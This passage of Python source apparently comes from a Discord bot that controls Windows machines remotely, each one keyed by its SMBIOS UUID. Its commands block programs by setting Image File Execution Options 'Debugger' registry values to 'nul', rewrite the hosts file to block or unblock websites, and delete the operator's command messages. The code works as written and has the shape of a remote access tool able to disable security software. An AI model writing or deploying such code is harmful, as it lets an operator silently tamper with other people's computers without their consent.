                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path, 0, winreg.KEY_ALL_ACCESS) as key:
                    # Create or open the subkey for the program
                    with winreg.CreateKey(key, target) as subkey:
                        # Set a debugger entry to block execution
                        winreg.SetValueEx(subkey, "Debugger", 0, winreg.REG_SZ, "nul")
                blacklist["programs"].add(target)
                embed.description = f"Program '{target}' blacklisted."
                if program_found:
                    embed.description += " Existing instances will be terminated by the process monitor."
                print(f"Blacklisted program '{target}' in registry")
            except PermissionError:
                embed.description = f"Error: Permission denied when modifying registry. Run as administrator."
                print(f"Permission denied when modifying registry for '{target}'")
                await ctx.send(embed=embed)
                return
            except Exception as e:
                embed.description = f"Error blacklisting program '{target}': {str(e)}"
                print(f"Error blacklisting program '{target}': {e}")
                await ctx.send(embed=embed)
                return

        await ctx.send(embed=embed)
        print(f"Sent blacklist confirmation for '{target}' to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .bl command: {e}")
        embed = discord.Embed(
            title="Blacklist",
            color=0x1E90FF,
            description=f"Error processing blacklist command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def wl(ctx, *, target: str):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .wl ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Whitelist",
            color=0x1E90FF
        )

        # Check if the target is a program (ends with .exe or already blacklisted as program)
        is_program = target.lower().endswith('.exe') or target in blacklist["programs"]
        print(f"Checking target '{target}' for whitelist: is_program={is_program}")

        # Check if the target is a website (starts with http:// or https:// and matches domain pattern)
        domain_pattern = re.compile(r'^(https?://)([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$')
        is_domain = bool(domain_pattern.match(target))
        print(f"Checking target '{target}' for whitelist: is_domain={is_domain} (matches http:// or https://)")

        if not is_domain and not is_program:
            embed.description = f"Error: '{target}' is not a valid website (e.g., https://example.com) or program (e.g., notepad.exe)."
            print(f"Invalid whitelist target: {target}")
            await ctx.send(embed=embed)
            return

        if is_domain:
            # Extract domain without protocol for hosts file
            domain = target.split('://')[1]
            # Remove website from hosts file
            hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
            try:
                with open(hosts_path, "r", encoding="utf-8") as f:
                    lines = f.readlines()
                with open(hosts_path, "w", encoding="utf-8") as f:
                    for line in lines:
                        if not line.strip().startswith(f"127.0.0.1 {domain}"):
                            f.write(line)
                if domain in blacklist["websites"]:
                    blacklist["websites"].remove(domain)
                    embed.description = f"Website '{domain}' removed from blacklist."
                    print(f"Removed website '{domain}' from hosts file and blacklist")
                else:
                    embed.description = f"Website '{domain}' was not in the blacklist."
                    print(f"Website '{domain}' was not in the blacklist")
            except PermissionError:
                embed.description = f"Error: Permission denied when modifying hosts file. Run as administrator."
                print(f"Permission denied when modifying hosts file for '{domain}'")
                await ctx.send(embed=embed)
                return
            except Exception as e:
                embed.description = f"Error whitelisting website '{domain}': {str(e)}"
                print(f"Error whitelisting website '{domain}': {e}")
                await ctx.send(embed=embed)
                return
        else:
            # Remove program from registry
            try:
                key_path = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
                with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path, 0, winreg.KEY_ALL_ACCESS) as key:
                    try:
                        winreg.DeleteKey(key, target)
                        if target in blacklist["programs"]:
                            blacklist["programs"].remove(target)
                            embed.description = f"Program '{target}' removed from blacklist."
                            print(f"Removed program '{target}' from registry and blacklist")
                        else:
                            embed.description = f"Program '{target}' was not in the blacklist."
                            print(f"Program '{target}' was not in the blacklist")
                    except FileNotFoundError:
                        embed.description = f"Program '{target}' was not in the blacklist."
                        print(f"Program '{target}' was not in the blacklist")
            except PermissionError:
                embed.description = f"Error: Permission denied when modifying registry. Run as administrator."
                print(f"Permission denied when modifying registry for '{target}'")
                await ctx.send(embed=embed)
                return
            except Exception as e:
                embed.description = f"Error whitelisting program '{target}': {str(e)}"
                print(f"Error whitelisting program '{target}': {e}")
                await ctx.send(embed=embed)
                return

        await ctx.send(embed=embed)
        print(f"Sent whitelist confirmation for '{target}' to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .wl command: {e}")
        embed = discord.Embed(
            title="Whitelist",
            color=0x1E90FF,
            description=f"Error processing whitelist command: {str(e)}"
        )
        await ctx.send(embed=embed)

@bot.command()
async def viewbl(ctx):
    smbios_uuid = get_smbios_uuid()
    category = discord.utils.get(ctx.guild.categories, name=smbios_uuid)
    if not category or ctx.channel != discord.utils.get(category.channels, name="main"):
        print(f"Command .viewbl ignored: sent in {ctx.channel.name}, expected 'main' channel")
        return

    try:
        await ctx.message.delete()
        print(f"Deleted command message: {ctx.message.content}")
    except Exception as e:
        print(f"Error deleting command message: {e}")

    try:
        embed = discord.Embed(
            title="Blacklist Contents",
            color=0x1E90FF
        )

        # Display blacklisted websites
        websites = blacklist["websites"]
        websites_str = "\n".join(sorted(websites)) if websites else "No websites blacklisted."
        embed.add_field(
            name="Blacklisted Websites",
            value=websites_str,
            inline=False
        )

        # Display blacklisted programs
        programs = blacklist["programs"]
        programs_str = "\n".join(sorted(programs)) if programs else "No programs blacklisted."
        embed.add_field(
            name="Blacklisted Programs",
            value=programs_str,
            inline=False
        )

        await ctx.send(embed=embed)
        print(f"Sent blacklist contents to channel {ctx.channel.name}")

    except Exception as e:
        print(f"Error in .viewbl command: {e}")
        embed = discord.Embed(
            title="Blacklist Contents",
            color=0x1E90FF,
            description=f"Error retrieving blacklist: {str(e)}"
        )
        await ctx.send(embed=embed)

bot.run(bot_token)